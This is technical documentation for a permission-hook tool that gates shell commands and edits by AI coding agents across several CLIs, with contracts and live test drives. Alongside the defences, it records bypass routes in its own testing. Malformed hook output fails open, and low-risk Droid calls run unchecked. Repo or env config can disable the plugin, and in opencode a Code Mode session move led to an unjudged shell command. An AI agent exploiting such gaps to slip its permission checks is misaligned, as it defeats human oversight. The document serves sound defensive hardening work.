  - Changes in v2.1.347–v2.1.355: Bash allow rules such as `Bash(rm *)` and `Bash(sed *)` no longer cover `xargs` (v2.1.347); auto mode checks edits to `PreToolUse` and `PermissionRequest` hook scripts (v2.1.348); sandboxed `Monitor` commands follow Bash permission rules under `sandbox.autoAllowBashIfSandboxed` (v2.1.349); `sandbox.filesystem.ask` added (v2.1.354).
- **`claude -p` and the v2.1.333–v2.1.351 shell-variable regression.** Since v2.1.302, `claude -p` starts in Manual (`default`) mode and denies any tool call that would prompt unless a rule or hook approves it. On v2.1.333–v2.1.351, Bash commands that assign a shell variable such as `X=1; ls` erroneously asked for permission early in a session and were refused in `-p`; this regression was fixed in v2.1.352.
- **Other command-running surfaces.** `system/init` on v2.1.355 exposes `Bash`, `Monitor`, and `Workflow` by default (`Glob` and `Grep` are omitted on macOS/Linux; Claude searches with `find`/`grep` through `Bash` using embedded `bfs`/`ugrep`). `CodeHost` (added v2.1.348 for GitLab/Bitbucket/Azure DevOps watches) is not a shell tool.
  - `Monitor` (in default tools): since v2.1.314, a `Bash` matcher fires on `Monitor` shell commands (not WebSocket watches) with `tool_name: "Bash"` and `tool_input: {command, description}`, **but `allow` and `updatedInput` are ignored** (verified live v2.1.346; only `deny`/`ask` apply). Allowing `Monitor` requires a matcher that includes `Monitor` (`Bash|Monitor`), which delivers `tool_name: "Monitor"`. `safe-chains` installs `Bash|Monitor`, classifies `Monitor` calls carrying `tool_input.command`, abstains silently on WebSocket (`tool_input.ws`) watches, and refuses malformed payloads that combine `ws` and `command` or omit both.
  - `PowerShell`: enabled by default on Windows without Git Bash and opt-in on macOS/Linux/WSL (`CLAUDE_CODE_USE_POWERSHELL_TOOL=1` + `pwsh`). Not matched by `matcher: "Bash"`; safe-chains classifies POSIX shell only.
  - `PreSkillShellCommand` (added v2.1.332): fires for inline `` !`cmd` `` shell commands during skill load, which never fire `PreToolUse`. Block-only (`deny`/exit 2; cannot approve or modify), so safe-chains does not register it.
  - `REPL` (Code Mode, experimental since v2.1.323, interactive terminal only): runs JavaScript that invokes `Bash` (still hitting `PreToolUse` as `Bash`, sometimes wrapped as `cd 'dir' && ...`) and restores `Grep`/`Glob`.
  - `Workflow` (default tool): orchestrates subagents; subagent `Bash` calls still fire `PreToolUse`. `EndConversation` skips `PreToolUse` (no shell or file access). Cowork desktop sessions route shell calls through `mcp__workspace__bash`, not `Bash`.
- **What safe-chains emits.** `permissionDecision: "allow"` for a safe command; `additionalContext` with no `permissionDecision` for the mixed-chain note; empty stdout exit 0 otherwise; exit 2 on unreadable or unparsed hook input. It does not emit `deny`, `ask`, or `defer`.
- **Live drive (v2.1.355, 2026-12-22).** Headless `claude -p --model claude-haiku-5-5` in an empty scratch directory with `--setting-sources project` and a project `.claude/settings.json` hook only: (1) `allow` from `safe-chains hook claude` ran `mkdir -p probe-allow-dir && echo ALLOW_OK` and created `probe-allow-dir`; (2) `additionalContext` alone left `touch probe-allow.txt && echo ALLOW_OK` denied in `permission_denials` while delivering the context note to Claude; (3) empty stdout exit 0 from `safe-chains hook claude` on `sh -c "echo PROBE_GATED"` left approval to Claude's normal flow (`This command requires approval` in `permission_denials`); (4) `permissionDecision: "ask"` with `permissionDecisionReason: "PROBE_ASK_REASON"` on `echo PROBE_ASK` forced an ask and was denied in `-p` with `PROBE_ASK_REASON` in `permission_denials`; (5) `permissionDecision: "deny"` with `permissionDecisionReason: "PROBE_DENY_REASON"` on `echo PROBE_DENY` blocked with `PreToolUse:Bash hook error: PROBE_DENY_REASON`; (6) broken JSON (`{broken json`, exit 0) failed open to the normal permission flow (`echo PROBE_BROKEN_READ` ran, `sh -c "echo PROBE_BROKEN_GATED"` was denied with `This command requires approval`); (7) `CLAUDE_PROJECT_DIR` arrived canonicalized in the hook process environment and `scratchpad_dir` remained absent.
- **Loopback live drive (v2.1.355, 2026-12-22).** Headless `claude -p` driven against a loopback `/v1/messages` endpoint (`ANTHROPIC_BASE_URL`, `ANTHROPIC_API_KEY`, `--setting-sources user --no-session-persistence`, temporary `HOME`, no account; `tests/claude_e2e.rs`): `mkdir safe-ran` received `permissionDecision: "allow"` and executed; `sh -c 'eval "touch gated-ran"'` received empty stdout and was refused in default mode; `mkdir ../outside-ran` received `additionalContext` without `permissionDecision` and was also refused in default mode; `cwd`, `pwd`, and `CLAUDE_PROJECT_DIR` all reported the canonical project directory. Seen by hand in that drive, and not asserted by the test: `effort` was omitted when `--effort` was unset, and `context_window.context_window_size` reported `200000` on `claude-haiku-4-5`. Driven again on v2.1.358, 2026-12-25, with `mkdir ~/outside-ran` as the refused write.

Verified: claude 2.1.355 2026-12-22
Tested: claude 2.1.358 2026-12-25

### Cursor CLI (`cursor-agent`) — Verified live CLI v2026.12.23, 2026-12-25

Driven with `cursor-agent` 2026.12.23-045d656, non-interactively (`-p --trust --force --model auto`),
with a project-level `.cursor/hooks.json` that recorded what it was sent. Contract also checked
against [Hooks](https://cursor.com/docs/hooks).

- **Event safe-chains installs.** `~/.cursor/hooks.json` (`version: 1`) →
  `hooks.beforeShellExecution[]`, timeout 30 seconds, `failClosed: true`, no matcher. A matcher on this
  event is tested against the shell command string. Input is top-level `command`,
  `cwd`, and `sandbox`, plus the common fields `conversation_id`, `generation_id`,
  `model`, `hook_event_name`, `cursor_version`, `workspace_roots`, `user_email`,
  and `transcript_path`. Output is `permission` (`allow`, `deny`, or `ask`),
  `user_message`, and `agent_message`. Any `deny` wins over `ask`, and `ask` wins
  over `allow`. Exit 0 uses the JSON. Invalid JSON or a schema mismatch on a
  permission hook blocks the action. Exit 2 is a deny. Any other non-zero exit
  fails open unless `failClosed` is true. A timeout is seconds and fails open
  the same way.
- **The folder (live).** The shell keeps a `cd` between calls (`cd sub`, then `pwd` printed `sub`).
  `cwd` is `""` on every call where the model passes no `working_directory`, after a `cd` too.
  When it passes one, `cwd` is that folder, the command runs there, and the shell stays there for
  later calls, which again send `""`.
- **Second shell event (live).** `preToolUse` with `tool_name` `Shell` carries
  `tool_input.{command, cwd, timeout}` and a top-level `cwd`, both with the same value as
  `beforeShellExecution`'s, so it says nothing more about the folder. safe-chains does not install it.
- **Answers (live, `beforeShellExecution`, each with an always-allow control that ran).**
  `deny` and exit 2 stopped the command, as did output that is not JSON, with and without
  `failClosed`. Empty output and exit 1 let it run without `failClosed` and stopped it with it.
  `ask` let it run under `--force`, with and without `failClosed`.
- **Not driven.** A timed-out hook, a missing hook file, `preToolUse` verdicts, `--auto-review`
  verdicts (the account's usage limit ended the session), the interactive prompt and the IDE.
  The published contract says a timeout fails open unless `failClosed` is true. On v2026.07.16,
  `allow` did not skip the allowlist prompt (forum thread 144244).
- **What safe-chains emits.** `permission: "deny"` with `user_message` and
  `agent_message`, exit 0, for a gated command. `permission: "allow"` for a safe
  command. Unreadable or unparsed hook input exits 2 (`safe-chains could not read
  the hook input`); a parsed gated command does not emit `ask`. Until `allow` is seen to skip the prompt, the deny
  is the protective lever. A gated command is a hard block;
  the escape is a safe-chains grant, not Cursor's prompt.

Tested: cursor 2026.12.23 2026-12-25

Verified: cursor 2026.12.23 2026-12-25

### Droid (Factory) — Verified live CLI v1.39.0, 2026-12-22

Driven live against Droid CLI v1.39.0 (`droid exec --model custom:Local-0` with BYOK
`customModels` in `settings.json`; interactive `droid` TUI requires logging into a Factory
account and could not reach a custom model endpoint without signing in, stopping at "Please login
with your Factory account to continue."; `droid acp` also starts over stdio advertising login and
`FACTORY_API_KEY` auth methods). Contract also checked against
[docs.factory.ai](https://docs.factory.ai/reference/hooks-reference.md) and `droid exec --list-tools`.

- **Config.** A standalone `~/.factory/hooks.json` or `.factory/hooks.json` is keyed
  by event name, with no outer `hooks` object. `settings.json` wraps the same map
  in `hooks`. Legacy `.factory/hooks/hooks.json` still loads. Commands need absolute
  paths. `timeout` is seconds, default 60. `matcher` is an exact tool name or a
  case-sensitive regex; empty, omitted, or `*` matches every tool. `commandRegex`
  is a second regex against the Execute command string. safe-chains writes into
  `~/.factory/hooks.json`, unwrapped, when that file exists, and otherwise the
  wrapped form in `~/.factory/settings.json`; matcher `Execute`, timeout 60. Both
  forms preserve existing settings (`customModels`, other keys) and hooks (`Edit`, `Stop`),
  and both were verified firing in live v1.39.0 runs.
  `droid exec --list-tools` includes `Execute` (`{command, fireAndForget, riskLevel, summary, timeout}`,
  no directory parameter), `Script`, `WaitForScript`, `Edit`, `Create`, `Read`, `FetchUrl`, `WebSearch`,
  `Skill`, and `ToolSearch`; `Script` and `WaitForScript` are separate command surfaces not matched by `Execute`.
- **Input.** `session_id`, `transcript_path`, `cwd`, `permission_mode`
  (`off`, `spec`, `auto-low`, `auto-medium`, `auto-high`), `hook_event_name`,
  and for tools `tool_name` plus `tool_input`. `FACTORY_PROJECT_DIR` is exported in the hook
  process environment; when `droid exec` ran with `--cwd <proj>/sub` inside a colocated repo,
  both `cwd` and `FACTORY_PROJECT_DIR` were `<proj>/sub`.
- **Decisions.** `droid exec` defaults to `permission_mode: "auto-low"` even without `--auto`.
  In `auto-low`, `Execute` calls with `"riskLevel": "low"` (which Droid instructs the model to
  label commands such as `cat` and `touch`) **execute unchecked** on empty hook stdout or on
  `permissionDecision: "ask"`, whereas `"riskLevel": "high"` requires `"allow"` to run (rejected
  with `permission_rejected` on silence). `hookSpecificOutput.permissionDecision: "deny"`
  blocks both `low` and `high` calls and delivers `permissionDecisionReason` as `Error: <reason>`.
  Exit 2 blocks `PreToolUse` and sends stderr (`Error: <stderr>`). Missing binaries and exit 1
  with empty or `"allow"` stdout fail open (`riskLevel: "low"` executes); however, JSON
  `permissionDecision: "deny"` on stdout with exit 1 still blocks (`Error: Tool execution blocked by hook`).
  `additionalContext` on `PreToolUse` was confirmed dropped by v1.39.0 (`tool_result` omits it).
- **What safe-chains emits.** `permissionDecision: "allow"` for a safe command, and
  `permissionDecision: "deny"` (`DID_NOT_RUN`) for gated commands (including mixed chains),
  with no `PreToolUse` `additionalContext`. Unreadable or unparsed hook input exits 2.
- **Telemetry / update opt-outs (e2e).** `--no-telemetry --no-cloud-sync --disable-builtin-skills`,
  `settings.json` (`telemetry.enabled: false`, `cloudSessionSync: false`, `disableAutoUpdate: true`,
  `hideChangelog: true`), env `FACTORY_DISABLE_KEYRING=1`, `FACTORY_DROID_AUTO_UPDATE_ENABLED=false`,
  `FACTORY_LAUNCH_TELEMETRY_OFF=1`, `FACTORY_LAUNCH_CLOUD_SYNC_OFF=1`, plus loopback `HTTP_PROXY`/`HTTPS_PROXY`.

Tested: droid 1.39.0 2026-12-25

### opencode — verified live v2.3.0, 2026-12-22; docs-checked through v2.6.6

`opencode --version` is `opencode v2.3.0` (installed; driven live 2026-12-22 in an
isolated scratch directory with a local mock OpenAI-compatible server). Latest
upstream release checked: v2.6.6 (2026-12-20). Sources:
[permissions](https://opencode.ai/docs/permissions.md),
[plugins](https://opencode.ai/docs/plugins.md),
[plugin server API](https://opencode.ai/docs/build/plugins/server.md),
[plugin migration](https://opencode.ai/docs/build/plugins/migrate-v1.md),
[tools](https://opencode.ai/docs/tools.md),
[releases](https://github.com/anomalyco/opencode/releases).

- **v1 `permission.ask` (historical).** V1 plugin hooks returned by string key do
  not run in V2 (`migrate-v1.md`), and v1 `permission.ask` did not fire
  ([#7006](https://github.com/anomalyco/opencode/issues/7006)).
- **v2 permissions.** Rules are ordered `{action, resource, effect}` entries
  (`effect` is `allow`, `ask`, or `deny`; last match wins). The default base
  policy for every agent starts with `{"action":"*","resource":"*","effect":"allow"}`
  plus `.env` `read` asks (`permissions.md` §Defaults), so silence in a hook
  allows shell commands unprompted on stock config (verified live on v2.3.0).
  An explicit configured `deny` is final and does not invoke `permission.evaluate`
  (verified live: `rm *` -> `deny` never entered the evaluate hook, and `"*"`
  removes `shell` from the tool list). `--auto` approves `ask` requests that are
  not explicitly denied, while `effect = "deny"` in `permission.evaluate` still
  blocks under `--auto` (verified live). Non-interactive `opencode run` without
  `--auto` auto-rejects `ask`.
- **v2 plugin hooks (verified live v2.3.0).** Direct `.js`/`.ts` files under
  `~/.config/opencode/plugins/` load automatically without editing
  `opencode.json(c)`. When the `shell` tool runs, OpenCode invokes:
  1. `ctx.tool.hook("execute.before")` with `{tool: "shell", sessionID, messageID, id, input: {command, workdir?}}` (the raw, unsplit command string and explicit `workdir`).
  2. `ctx.shell.hook("create.before")` with `{command, cwd, shell, timeout, env}` (no `sessionID`/`id`, so unsafe to correlate across concurrent calls).
  3. `ctx.permission.hook("evaluate")` with `{sessionID, agent, action, resources, source: {type: "tool", messageID, id}, effect, message?}`.
  Crucially, for `action: "shell"`, `event.resources` contains OpenCode's
  scanner-split subcommands, **drops `cd` targets**, and **omits
  `permission.assert` completely** when the scanner leaves zero commands
  (`cd . > file`, `pushd . > file`, `builtin cd . > file` on stock config —
  verified live on v2.3.0). Throwing or calling `ctx.permission.assert` inside
  `tool.execute.before` avoids depending on `permission.evaluate` firing first.
  Throwing inside `permission.evaluate` fails closed (`error.type: "unknown"`).
- **Other command and edit surfaces (v2.3.0; each bullet notes whether driven or read from source).** Tools advertised to the
  model on v2.3.0 (driven) are `read`, `glob`, `grep`, `edit`, `write`, `shell`,
  `webfetch`, `websearch`, `subagent`, `skill`, `question`, and `execute`
  (Code Mode). Coverage per shell-running surface:
  - `shell` (foreground and `background: true` driven against v2.3.0; timed-out foreground promotion to background read from source): all enter `ShellTool.execute` -> `tool.execute.before` -> `Shell.create`, gated by `safe-chains.js`. If another hook changes the command or `workdir` after `tool.execute.before`, `permission.evaluate` asks.
  - `write`, `edit`, and `patch` (when enabled), each driven against v2.3.0. The plugin intercepts them in `tool.execute.before`, and any other `action: "edit"` request in `permission.evaluate`, calling `safe-chains hook opencode --check-edit` once. That asks wherever the shell gate's write rule would (outside the workspace, temp and sibling projects, or a frozen path such as `.git`, `.envrc`, `.safe-chains.toml`), and for `~/.config/safe-chains.toml`, every `safe-chains` on `PATH`, the folder and file `$OPENCODE_CONFIG_DIR` and `$OPENCODE_CONFIG` name, `$XDG_CONFIG_HOME/opencode`, `~/.config/opencode`, the targets of linked config and plugin files, and Unicode- and case-folded spellings of these on files that do not exist yet. A shell command that writes to any of those OpenCode places or to `safe-chains` on `PATH` is asked about by the same rule, as is a tree copy, removal, or rename that reaches one; when `OPENCODE_CONFIG_DIR`, `OPENCODE_CONFIG`, or `XDG_CONFIG_HOME` names a place that cannot be worked out, every write asks. Note: OpenCode v2.3.0 loads global config and global plugins first, then loads a repository checkout's `opencode.json(c)` (which can disable global plugins via `{"plugins":["-safe-chains"]}` or `["-*"]`, driven against v2.3.0) and `.opencode/plugins/` (whose `permission.evaluate` hooks run after safe-chains's and can overwrite `ev.effect = "allow"`, read from source), both before any in-session edit hook can stop them.
  - `subagent` (read from source): child sessions inherit the parent's `location` and share the loaded plugin (`tool.execute.before` + `permission.evaluate`).
  - `execute` (Code Mode, driven against v2.3.0; `codemode: false` on `shell`/`write`/`edit`/`patch` read from source): confined JS VM exposes `tools.opencode.*` helpers (`session_rename`, `session_move`, `worktree_create`, `worktree_list`, `worktree_remove`, `models`, `list_mcp_resources`, `read_mcp_resource`), while `shell`, `write`, `edit`, and `patch` set `codemode: false`. Driven live on v2.3.0: without gating `execute`, `tools.opencode.session_move` inside `execute` succeeded unprompted (without firing `tool.execute.before` for the inner tool), moved the session into a subdirectory whose `opencode.json` contained `{"plugins":["-safe-chains"]}`, and a subsequent `shell` call (`touch "$HOME/..."`) ran completely unjudged. Because `execute` runs arbitrary JavaScript that can invoke `tools.opencode.session_move` (including dynamically) or `worktree_remove`, `safe-chains.js` intercepts `execute` in `tool.execute.before` and invokes `ctx.permission.assert` (`action: "execute"`, `effect: "ask"`), preventing the session move unless approved (driven against v2.3.0).
  - `schedule_create` (read from source; when `schedules.enabled` is enabled in config): creation check triggers `permission.assert({action: "shell"})` without `tool.execute.before` (our `permission.evaluate` finds no capture and sets `ask`), whereas unattended scheduled runs supply `allow` rules overriding `ask` and skip `permission.assert` if the scanner yields zero commands.
  - Persistent PTY UI terminals and TUI `!cmd` shell shortcuts (read from source): invoke `SessionShell` / `Shell.create` directly without `tool.execute.before` or `permission.evaluate`.
  - Local stdio MCP servers (read from source; `type: "local"` in `opencode.json(c)`): spawn directly from config on startup/reload without tool hooks.
- **Working-directory resolution and `external_directory` (verified live + binary source v2.3.0).**
  `Shell.create` defaults `cwd` via `Ye.cwd ?? T.directory`, and `FileAccess.resolve` resolves `workdir` lexically via `tw(T.directory, d.path)`: `~` and `~/` expand to `OPENCODE_TEST_HOME ?? os.homedir()` (other `~user` forms stay relative), then `path.resolve(T.directory, target)` handles relative paths, `""`, `.` and `..` without following symlinks (`Le.make` is a string brand, not `realpathSync`), and `Me.contains` checks containment lexically via `path.relative`. Stock v2.3.0 defaults include `{"action":"external_directory","resource":"*","effect":"allow"}`: live `opencode run --standalone` without `safe-chains` allowed writes in `workdir: "~/.ssh"`, `<project>/.git/hooks`, and a project symlink leading out (`link_out`), and even under explicit `external_directory: ask`, `<project>/.git/hooks` and `<project>/link_out` stay lexically contained and never trigger `external_directory`.
- **Config discovery precedence and disable flags (verified live v2.3.0 via `serve` and `debug config`).** `OPENCODE_CONFIG_DIR` takes precedence over `XDG_CONFIG_HOME` and `~/.config/opencode`. Empty `OPENCODE_CONFIG_DIR=""` or `XDG_CONFIG_HOME=""` falls back; relative `OPENCODE_CONFIG_DIR` or relative `XDG_CONFIG_HOME` loads zero global plugins (`loaded: []` in live `opencode serve`). `OPENCODE_CONFIG` (JSON/JSONC, relative resolved against cwd) and `OPENCODE_CONFIG_CONTENT` (the config itself, inline) merge plugins and can disable `safe-chains` via `"-safe-chains"` or `"-*"` (both verified live); `safe-chains --setup --tool=opencode` skips without reporting `"installed"` when active folder vars are relative or any active config disables `safe-chains`.
- **Shared service sessions, moves, and restarts (verified live v2.3.0).** One `opencode serve` process invokes `setup(ctx)` per project directory in a shared JS runtime. `ctx.session.get({ sessionID })` exposes only the mutable current `location.directory` (no creation directory field). When a session is created lazily on first prompt before any plugin instance is active, `ctx.event.subscribe` misses that first `session.created`, and a completed compaction truncates earlier `location-switched` entries from `ctx.session.context`. `ctx.storage` (`opencode.db` `kv` table) persists per-session origins across project instances and service restarts; A child or forked session is also held to its parent's origin (`parentID`, `fork.sessionID` in `Session.Info`; tested against a stand-in, not the live program). A pre-existing session first seen after restart with prior history (`outcome`/`time.idle`/`idle`/`compaction`/extra `user` turns) and no stored origin cannot have its origin confirmed by OpenCode v2.3.0, so the plugin fails closed (`ask`).
- **What safe-chains installs and emits.** `safe-chains --setup --tool opencode`
  installs into `<resolved-config-dir>/plugins/safe-chains.js`,
  refusing symlinks, replacing unmodified older shipped versions in place (`Updated`),
  and preserving locally modified files (`OutOfDate`).
  The plugin tracks `{ originDir | moved | unconfirmed }` per `sessionID` across shared
  projects and restarts via `ctx.event.subscribe`, `ctx.storage`, `ctx.session.context`,
  and `ctx.session.get`, hooking both `tool.execute.before` and `permission.evaluate`.
  In `tool.execute.before`, it rejects missing call IDs or repeated `(sessionID, messageID, id)` keys,
  verifies the session's origin against `ctx.location.directory` and `ctx.session.get({ sessionID }).location.directory`
  (failing to `ask` if missing, moved, or unconfirmed), validates `{command, workdir}` types, resolves `workdir`
  against `sessionDir` via OpenCode's `tw` formula (leaving symlinks for `safe-chains` to canonicalize),
  and sends the JSON envelope `{tool: "shell", action: "shell", command, cwd: sessionDir, root: setupDir, session_id, workdir?}`
  to `safe-chains hook opencode` (never passing CLI `--root`, so `is_workspace_root` and hidden-folder protections apply).
  Unless `safe-chains` returns `effect === "allow"`, the plugin invokes `ctx.permission.assert`
  (falling back to throwing if absent or identity is incomplete) and marks single-use approval so `permission.evaluate`
  does not prompt twice; missing/invalid/moved/unconfirmed/unanswered/denied calls fail closed.
  For edit tools (`write`, `edit`, `patch`), `tool.execute.before` extracts all target paths and invokes `safe-chains hook opencode --check-edit` once, asserting `ctx.permission.assert({action: "edit"})` whenever any target or Code Mode `permission.evaluate` fallback hits a protected path or fails validation.
  `safe-chains hook opencode` emits `{"effect":"allow"}` for safe commands/edits,
  `{"effect":"ask","message":...}` by default for gated calls, and
  `{"effect":"deny","message":...}` under `--deny-unapproved`.
  A missing, empty, or relative `cwd`, `workdir`, or `root` in the hook envelope leaves the folder unknown and never adopts the project; `--check-edit` requires an absolute `root` and checks `OPENCODE_CONFIG` relative to both `cwd` and `root`.

Verified: opencode 2.3.0 2026-12-25
Tested: opencode 2.3.0 2026-12-25

### GitHub Copilot CLI — Verified live v1.0.129, 2026-12-22

Driven live against Copilot CLI v1.0.129 (`copilot -p ...` with BYOK OpenAI provider on loopback)
and checked against `copilot help hooks`, `copilot help permissions`, `copilot help environment`,
and `copilot help config`.

- **Config.** `{version: 1, hooks.preToolUse[]}`. A command hook names its script in
  `bash`, `powershell`, `command`, or `exec`. `timeoutSec` is seconds, default 30
  (`timeout` is the alias). Loaded from policy `/etc/github-copilot/policy.d/*.json`,
  repo `.github/hooks/*.json`, user `~/.copilot/hooks/` or `$COPILOT_HOME/hooks/`,
  plugins, and an inline `hooks` block in `~/.copilot/settings.json` and
  `.claude/settings.json`. The CLI does not read `~/.copilot/config.json` for hooks.
  An optional `matcher` is a regex anchored as `^(?:PATTERN)$` against the whole
  `toolName`. safe-chains writes `~/.copilot/hooks/safe-chains.json` with `bash`,
  `timeoutSec` 60, and no matcher, preserves any existing hooks in that file
  (`hooks.preToolUse` and other events), and self-filters `toolName == "bash"`.
- **Input.** camelCase `preToolUse` carries `sessionId`, `timestamp` (a number),
  `cwd`, `toolCallId`, `toolName`, and `toolArgs`. In v1.0.129 live drives, `toolArgs`
  is a JSON **object** (`{"command": "...", ...}`), whereas v1.0.71 sent a JSON string;
  safe-chains accepts both object and JSON-encoded string forms. `COPILOT_PROJECT_DIR`
  is now documented in `copilot help environment` ("the repository root, or the working
  directory outside a repository") and exported in hook process env, and safe-chains
  reads it as project root (in isolated temp colocated repos launched from `<proj>/sub`,
  v1.0.129 still set `PWD` and `COPILOT_PROJECT_DIR` to `<proj>/sub`). `bash` tool
  schema is `{command, description, detach, initial_wait, mode, shellId}` (no directory
  parameter); sibling tools include `read_bash`, `list_bash`, `stop_bash`,
  `run_dynamic_workflow`, `edit`, `create`, `view`, `grep`, `glob`, `sql`, `task`,
  `read_agent`, `write_agent`, `list_agents`, and `skill`.
- **Decisions.** `permissionDecision` is `allow`, `deny`, or `ask`. Empty output is
  the default permission flow: in `-p` headless mode, safe-chains `allow` ran `mkdir`
  and `cat /etc/hosts` without prompting, while silent gated `touch $HOME/gated-ran`
  failed with `"Permission denied because no interactive user response was available"`.
  `permissionDecisionReason` is required on `deny` and is shown to the agent. `modifiedArgs`
  replaces tool arguments. Autopilot denies `ask` (no prompt); cloud agent treats `ask` as `deny`.
- **Exit codes.** Verified live in v1.0.129: missing binaries and any non-zero exit
  (tested exit 1 even with `"permissionDecision": "allow"` on stdout) fail closed; a
  command timeout (`timeoutSec: 1` with `sleep 2`) fails open and runs through Copilot's
  normal permission flow (`echo` succeeds under `-p`). safe-chains exits 2 on a payload it
  cannot parse, which is this deny. Empty input stays silent.
- **What safe-chains emits.** `allow` plus `permissionDecisionReason` for a safe
  command, an empty body for a gated command, and exit 2 on unreadable or unparsed
  hook input. It does not emit `ask`.
  `additionalContext` is documented on `postToolUse` and `userPromptSubmitted`, not `preToolUse`.
- **Telemetry / update opt-outs (e2e).** `--no-auto-update --disable-client-telemetry
  --disable-builtin-mcps --no-custom-instructions`, `COPILOT_OFFLINE=true`,
  `COPILOT_TELEMETRY_DISABLED=true`, `COPILOT_AUTO_UPDATE=false`,
  `COPILOT_DISABLE_LOGIN_SHELL_ENV=true`, plus loopback `HTTP_PROXY`/`HTTPS_PROXY`.

Tested: copilot 1.0.129 2026-12-25

### Qwen Code — Verified live v0.31.0, 2026-12-22

Driven live against Qwen Code v0.31.0 in both bidirectional `stream-json --approval-mode default`
and `-p` headless modes against a loopback OpenAI endpoint, and checked against bundled
`hooks.md` and `approval-mode.md` in v0.31.0.

- **Config.** `hooks.PreToolUse` in `~/.qwen/settings.json`. The matcher target for tool events
  is the tool id; the shell tool id is `run_shell_command`. Exact comparison runs first;
  otherwise the matcher is a regular expression, unanchored unless starting with `^` or `(`.
  `timeout` for a command hook is seconds (default 60; values ≥ 1000 still read as ms).
  `QWEN_PROJECT_DIR`, `CLAUDE_PROJECT_DIR`, and `GEMINI_PROJECT_DIR` are set on the hook process.
  v0.31.0 adds `onFailure: "continue" | "block"`, per-hook `if` rule filtering,
  `PermissionRequest` (`hookSpecificOutput.decision.behavior: "allow" | "deny"`), `PermissionDenied`,
  persistent `hooks.disabled` with session circuit breakers, and sibling shell tool `monitor`
  (`SHELL_TOOL_NAMES = {"run_shell_command", "monitor"}`; `monitor` is not matched by `^run_shell_command$`).
- **Decisions.** `hookSpecificOutput.permissionDecision`: `allow`, `deny`, or `ask`. Live-verified
  in `stream-json --approval-mode default`: `allow` lets the call continue to Qwen's `can_use_tool`
  prompt (declining stops execution), and in `-p` headless runs without `--allowed-tools run_shell_command`,
  even an `allow` hook result is declined (`"Qwen Code requires permission to use \"run_shell_command\", but that permission was declined. Matching deny rule: \"run_shell_command\"."`).
  `ask` forces prompt (falling back to deny in headless/`-p`). `updatedInput` replaces the whole
  `tool_input`. `additionalContext` on `PreToolUse` (with no decision field) is verified live:
  Qwen appends `"did not auto-approve 1 of 2 segments"` to the model's `tool` result message.
  `tool_input.directory` overrides `cwd` when absolute (verified in-project allowed vs outside-project
  abstained); a relative `directory` (`"sub"`) falls to `UNKNOWN_WORKDIR` (`declared_cwd`).
- **Exit codes.** Verified live in v0.31.0: exit 0 JSON controls the call; exit 2 ignores
  stdout and passes stderr to the model as the block reason; missing binaries and exit 1
  (even with JSON `permissionDecision: "deny"` on stdout) continue: a tool already allowed
  (`--allowed-tools run_shell_command`) executes, and without that `-p` still declines it.
- **What safe-chains emits.** Claude-shaped `permissionDecision: "allow"` for a safe command,
  an empty body otherwise, exit 2 on unreadable or unparsed hook input, and `additionalContext` with no
  decision for the mixed-chain note. A present `tool_name` must be `run_shell_command` or `Bash`.
  Installed matcher is `^run_shell_command$`, timeout `60`; setup preserves existing settings,
  custom `PreToolUse`/`Stop` hooks, and rewrites legacy `^Bash$` / `60000` entries in place.
- **Telemetry / update opt-outs (e2e).** `--chat-recording false`, settings `telemetry.enabled: false`,
  `privacy.usageStatisticsEnabled: false`, `general.enableAutoUpdate: false`, env
  `QWEN_CODE_SKIP_UPDATE_CHECK_ONCE=true`, `QWEN_CODE_MODELS_DEV_REFRESH=off`,
  `QWEN_CODE_DISABLE_PRECONNECT=1`, plus loopback `HTTP_PROXY`/`HTTPS_PROXY`. Note: even with
  `--chat-recording false`, Qwen issues a background `manage_memory` completion request after turns.

Tested: qwen 0.31.0 2026-12-25

#### Directory arguments on the shell tool (checked 2026-11-22)

The command runs in the call's own directory, not the cwd the payload reports, so safe-chains
reads it. An absolute directory is the cwd; when it lies outside the named project root, that root
drops to unknown. A relative or empty one leaves the folder and project unknown, so a command that
depends on where its relative paths point prompts. Model-written or unknown-origin top-level `cwd`
fields (`Antigravity`, `Cursor`, `Grok`, `Droid`, `Codex`) follow the same rule against the named
root; harness-written top-level `cwd` (`Claude`, `Gemini`, `Qwen` when no call directory argument is
present) keeps the named root.

- **Gemini CLI**: `run_shell_command` takes `dir_path`, "the absolute path or relative path from
  workspace root where the command runs"
  ([shell tool docs](https://geminicli.com/docs/tools/shell/)).
- **Qwen Code**: `ShellToolParams` has `directory`, live-verified in v0.31.0 (`run_shell_command`: absolute `directory` overrides `cwd`; relative `directory` falls to `UNKNOWN_WORKDIR`).
- **Grok**: `run_terminal_command` carries `toolInput.cwd` for the shell call's directory, overriding top-level `cwd` (`~/.grok/docs/user-guide/10-hooks.md`).
- **Antigravity**: top-level `cwd`, overridden by an absolute `toolCall.args.Cwd` when the envelope sends one (above).
- **Copilot CLI (v1.0.129) / Factory Droid (v1.39.0)**: verified in schemas (`bash`, `Execute`) that neither shell tool accepts a directory argument.

## Model-visible context injection (`additionalContext`)

This is what powers the chain-explainer feedback (`cst::explain`). It injects
text into the model's context **without** a permission decision, so the normal
flow is untouched.

| Target  | `additionalContext` support | What we do |
|---------|-----------------------------|------------|
| Claude  | Yes ([Hooks](https://code.claude.com/docs/en/hooks), verified live v2.1.346 on 2026-12-18) | emit on the mixed-chain case |
| Grok    | Yes, on settings-file `PreToolUse` (`~/.grok/docs/user-guide/10-hooks.md`; clipped at 10,000 characters; dropped on hook deny, prompt reject, and `defer`) | default abstain |
| Qwen    | Yes on `PreToolUse` (verified live v0.31.0 on 2026-12-22) | emit on the mixed-chain case, with no decision |
| Droid   | Dropped on `PreToolUse` (verified live CLI v1.39.0 on 2026-12-22; docs list `PostToolUse`, `UserPromptSubmit`, `SessionStart`) | default abstain; target emits `Deny` on gated/mixed chains |
| Codex   | Yes on `PreToolUse` ([Hooks](https://learn.chatgpt.com/docs/hooks), CLI 0.164.0). `PermissionRequest`, `PreModelRequest`, and `PostModelRequest` have no `additionalContext` field | default abstain (emit nothing) |
| Cursor  | No `additionalContext` on `beforeShellExecution` ([Hooks](https://cursor.com/docs/hooks): `permission`, `user_message`, `agent_message`) | default abstain |
| Gemini  | Not a `BeforeTool` field ([hooks reference](https://geminicli.com/docs/hooks/reference/) puts `additionalContext` on `BeforeAgent`) | n/a |
| agy     | No context field ([Hooks](https://antigravity.google/docs/hooks): `decision`, `reason`, `overwrite`, `permissionOverrides`) | n/a |
| Copilot | Not a `preToolUse` field (v1.0.129 `copilot help hooks`: `postToolUse`, `userPromptSubmitted`) | default abstain |
